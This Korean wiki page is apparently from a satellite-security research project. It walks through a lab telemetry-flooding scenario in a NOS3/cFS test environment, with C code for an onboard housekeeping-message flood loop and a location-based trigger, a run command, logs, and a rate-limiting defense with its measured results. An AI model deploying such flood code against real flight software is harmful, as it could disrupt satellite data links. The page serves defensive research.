# Telemetry flooding
*This page is available in Korean only.*

*탑재 앱이 정상 형식의 HK 텔레메트리를 반복 송신해 같은 경로의 파일 데이터 수신량이 감소한다.*

[위키](Home.md) > [공격 시나리오](Attack-Scenarios.md) > 실행 > 텔레메트리 플러딩

## 설명

TRIGGER가 위치 조건을 확인하면 위성 내부 SB로 부하 시작 명령을 한 번 송신한다. 이후 ATTACK 앱이 HK 버스트를 반복 생성한다. 지상에서 명령을 반복 송신하는 방식이 아니다. 같은 SB·TO 경로를 사용하는 파일 데이터의 수신량을 측정한다.

SPARTA [EX-0013.01](https://sparta.aerospace.org/technique/EX-0013/01/)(Flooding: Valid Commands)에 대응한다. 이 기법의 설명에는 정상 형식의 내부 버스·HK 메시지 과다 발생이 포함된다. 실제 부하는 원격명령이 아니라 HK 텔레메트리다.

NAV는 시험 입력이고 네트워크는 컨테이너 내부의 로컬 UDP다. 무선 가시 범위·대역폭과 망 트윈 경로의 영향은 수신 결과에 포함하지 않았다. 60초 이후의 재전송과 자동 회복은 측정하지 않았다.

## 자원

| 항목 | 구성 |
|---|---|
| 탑재 앱 | TRIGGER, ATTACK, CF, TO |
| 도구 | Python, Bash, Docker, GCC/CMake |
| 트리거 | `onboard_activation/onboard_trigger_app.c` |
| 부하 발생 | 외부 NOS3 `components/attack/fsw/cfs/src/attack_app.c` |
| 출력 제한 | `defense/to_guard.h`, `guard.h` |
| 수신 기록 | `udp-frames.jsonl`, `report_tm_file.py` |
| 시험 파일 | NOS3 GNC/NAV DS 기록 119,054바이트 |

- 수행 환경: [시스템 구조](System-Architecture.md#flight-software-test-environment)의 비행 소프트웨어 시험 환경. 명령은 `research` 브랜치의 호스트 프로젝트 루트에서 실행한다
- 전제: ATTACK·TRIGGER가 탑재된 상태에서 시작한다. 원시 파일과 기존 빌드가 준비돼 있어야 한다
- SPARTA 기법: [EX-0013.01](https://sparta.aerospace.org/technique/EX-0013/01/) Flooding: Valid Commands
- 증거(`research` 브랜치 `evidence/telemetry/`): `onboard_trigger.jsonl`(탑재 트리거), `attack_load_stats.jsonl`(부하 카운터), `tm_guard.jsonl`(TO 감시·제한), `driver.jsonl`(관측 구간), `summary.json`(결과), `execution.json`(실행 설정), `evidence/manifest.json`(원본 해시값)
- 원본 디렉터리: `live_ot/results/onboard-tm-file-matrix/r1-b100-d1/`(`research` 브랜치). 전체 UDP 프레임과 cFS 로그는 VM 원시 기록에 있다

---

## 풀이

### 1단계. HK 버스트 구현

일반 HK 응답과 별도로 부하 발생 경로를 추가했다. `ATTACK_EmitHkBurst()`의 반복부다.

```c
for (uint32_t i = 0; i < ATTACK_AppData.hk_flood_burst; ++i)
{
    ++ATTACK_AppData.hk_flood_sent;
    int32 status = ATTACK_TransmitLoadHousekeeping();
    if (status == CFE_SUCCESS) ++ATTACK_AppData.hk_flood_transmit_ok;
    else ++ATTACK_AppData.hk_flood_transmit_error;
}
```

`ATTACK_TransmitLoadHousekeeping()`은 HK 패킷에 시각을 기록한 뒤 `CFE_SB_TransmitMsg`로 송신한다. `interval_ticks=10`은 이 구현에서 명목 100ms 대기다. burst 5·20·100을 비교하고, 실제 발생률은 로그로 계산한다.

---

### 2단계. NAV 트리거 추가

`onboard_trigger_app.c`는 NAV의 ECEF 위치와 지상국 위치로 앙각을 계산한다. 지상국은 위도 34.43°, 경도 127.53°이며 발동 조건은 앙각 8° 이상이다.

```c
bool send = !fired && elevation >= minimum;
/* 조건 충족 시 명령을 구성한 뒤 SB에 전송 */
CFE_MSG_SetFcnCode(CFE_MSG_PTR(cmd.CmdHeader), ATTACK_SET_LOAD_CC);
cmd.IntervalTicks = interval;
cmd.Burst = burst;
result = CFE_SB_TransmitMsg(CFE_MSG_PTR(cmd.CmdHeader), true);
if (result == CFE_SUCCESS) fired = true;
```

`fired`는 같은 실행에서 시작 명령의 중복 송신을 방지한다. 시작 명령 이후의 반복은 ATTACK 앱이 수행한다. 위치 조건의 판정은 [PNT 지오펜싱](PNT-Geofencing.md)에 있다.

---

### 3단계. 파일 전송 시험 실행

대응 조건을 재현하는 명령이다. 출력 디렉터리는 새로 지정한다. 완료된 대표 기록은 `r1-b100-d1`이다.

```bash
python3 live_ot/scenarios/onboard_activation/run_tm_file.py live_ot/results/tm-walkthrough-b100-d1 --to live_ot/results/defense-to-build2/to-guard.so --attack live_ot/results/defense-attack-build2/attack-v2.so --burst 100 --defend 1
```

무대응 조건은 `--defend 0`, 정상 조건은 `--burst 0 --defend 1`이다. 실행기는 `onboard-activation-build7/trigger-onboard.so`, 기존 DS 파일, NOS3 실행 설정도 참조한다.

파일의 경로는 `CF → SB → TO → 로컬 UDP`다. 발동 조건은 통제된 NAV 패킷으로 충족시킨다. 실제 궤도에서 지상국 가시 범위에 진입해 발동한 통합 시험이 아니다.

---

### 4단계. 트리거·첫 버스트 확인

`onboard_trigger.jsonl` 11행:

```json
{"event":"onboard_load_command","monotonic_s":36308.440375730,"elevation_deg":90.000000,"latitude_deg":34.430000,"longitude_deg":127.529999,"nav_packets":101,"fired":1,"transmit_status":0}
```

`attack_load_stats.jsonl` 1행:

```json
{"event":"first_burst","monotonic_s":36308.440420781,"attempted":0,"transmit_ok":0,"transmit_error":0,"interval_ticks":10,"burst":100}
```

`fired=1`과 `transmit_status=0`은 시작 명령의 송신 성공이다. 이어서 기록된 `first_burst`는 부하 반복의 시작이다. 첫 버스트 로그는 카운터를 증가시키기 전에 기록되므로 `attempted=0`이다. 이 대표 시험의 앙각은 통제 입력으로 90°가 됐다.

---

### 5단계. 속도 제한 관측

TO는 MID `0x09F0`을 경로별로 감시한다. 대응 조건의 제한은 1초당 50개, 토큰 용량은 8개다. 토큰이 부족한 메시지는 즉시 제한한다. 초과 창이 2회 연속이면 해당 MID를 지속 차단한다.

`tm_guard.jsonl` 1행:

```json
{"event":"init","enabled":1,"mid":2544,"limit_per_s":50,"hold_windows":2}
```

`tm_guard.jsonl` 12행:

```json
{"event":"alarm","monotonic_s":36310.454224227,"mid":2544,"route":0,"observed":311,"admitted":113,"policy_dropped":198,"alarm":1,"enabled":1}
```

`observed`는 TO가 관측한 메시지 수, `admitted`는 출력 정책이 통과시킨 수, `policy_dropped`는 정책으로 제한한 수다. 파일 수신 성공 수나 ATTACK의 전체 발생량과는 다른 지표다. MID는 인증된 송신자 식별자가 아니다.

---

### 6단계. 타임라인

대표 기록은 1회차 / burst 100 / 대응이다. 시각은 파일 전송·관측 시작 표지를 0초로 둔 경과 시간이다.

| 사건 | 관측 시작 이후 s |
|---|---:|
| 파일 전송·60초 관측 시작 | 0.000000 |
| 탑재 부하 명령 송신 | 0.049868 |
| 첫 버스트 진입 | 0.049913 |
| TO 경보 | 2.063717 |
| 관측 종료·정리 시작 | 59.999644 |
| 부하 중지 기록 | 60.032573 |

---

### 7단계. 결과 확인

종료 카운터는 `attack_load_stats.jsonl` 2행이다.

```json
{"event":"stopped","monotonic_s":36368.423080539,"attempted":59700,"transmit_ok":59700,"transmit_error":0,"interval_ticks":10,"burst":100}
```

| 지표 | 대표 대응 실행 |
|---|---:|
| 실제 발생률 | 995.288 msg/s |
| 원본 파일 | 119,054 bytes |
| 수신한 고유 파일 데이터 | 110,054 bytes |
| 파일 수신율 | 92.440% |
| 미수신 데이터 | 9,000 bytes |
| 파일 완전 수신 | 미완료 |

`transmit_ok=59700`은 SB 송신 API의 성공 횟수이며 지상 수신 성공 횟수가 아니다. 제한은 TO의 출력 경계에서 적용되므로 상위 SB에서 손실된 파일 데이터는 복구하지 못한다. 이 실행에서 출력 경로는 유지됐고 9,000바이트가 수신되지 않았다.

수신율은 중복을 제외한 파일 바이트 기준이다. CFDP Class 1이며 알려진 원본 정보로 재조립했다. CFDP 트랜잭션의 완료 판정이나 Class 2 재전송 결과가 아니다. 전체 조건의 비교는 [자원 경합](Resource-Contention.md)에 있다.

---

이 시나리오의 운용 관측, 대조 지점, 근거는 [시나리오별 영향](Impact-By-Scenario.md#telemetry-flooding)에 있다.
